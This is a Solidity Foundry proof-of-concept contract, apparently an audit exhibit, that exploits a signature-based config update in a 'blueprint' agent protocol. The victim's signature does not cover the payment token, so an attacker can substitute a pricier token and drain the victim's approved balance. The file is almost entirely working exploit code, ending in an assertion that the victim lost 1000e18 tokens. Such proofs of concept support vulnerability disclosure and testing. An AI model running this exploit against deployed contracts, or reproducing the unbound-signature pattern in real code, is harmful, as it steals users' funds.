// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9110_L05_r1 is ExhibitHarness {
    address constant FEE_WALLET = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);
    address constant PRIVATE_WORKER = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);
    address constant ATTACKER = address(0xBEEF);
    uint256 constant USER_PK = 0xA11CE;

    address user;
    MockERC20 expensiveToken;
    bytes32 projId;
    bytes32 reqId;

    function exploit() internal override {
        user = vm.addr(USER_PK);
        expensiveToken = new MockERC20();
        _victim(user);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(expensiveToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);

        _setupProtocol();
        _setupUserState();
        _attack();
    }

    function _setupProtocol() private {
        blueprint.setFeeCollectionWalletAddress(FEE_WALLET);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.addPaymentAddress(address(expensiveToken));
        blueprint.setUpdateCreateAgentTokenCost(address(expensiveToken), 1000e18);
    }

    function _setupUserState() private {
        mockToken.mint(user, 1000e18);
        vm.prank(user);
        mockToken.approve(address(blueprint), type(uint256).max);
        expensiveToken.mint(user, 1000e18);
        vm.prank(user);
        expensiveToken.approve(address(blueprint), type(uint256).max);

        projId = keccak256("proj");
        vm.prank(user);
        reqId = blueprint.createAgentWithToken(
            projId,
            "base64Proposal",
            PRIVATE_WORKER,
            "serverURL",
            address(mockToken)
        );
    }

    function _attack() private {
        string memory updatedConfig = "updatedConfig";
        bytes32 digest = blueprint.getRequestDeploymentDigest(projId, updatedConfig, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(USER_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 balBefore = expensiveToken.balanceOf(user);
        vm.prank(ATTACKER);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(expensiveToken),
            projId,
            reqId,
            updatedConfig,
            sig
        );
        uint256 balAfter = expensiveToken.balanceOf(user);
        assertEq(balBefore - balAfter, 1000e18, "user drained via token substitution");
    }
}
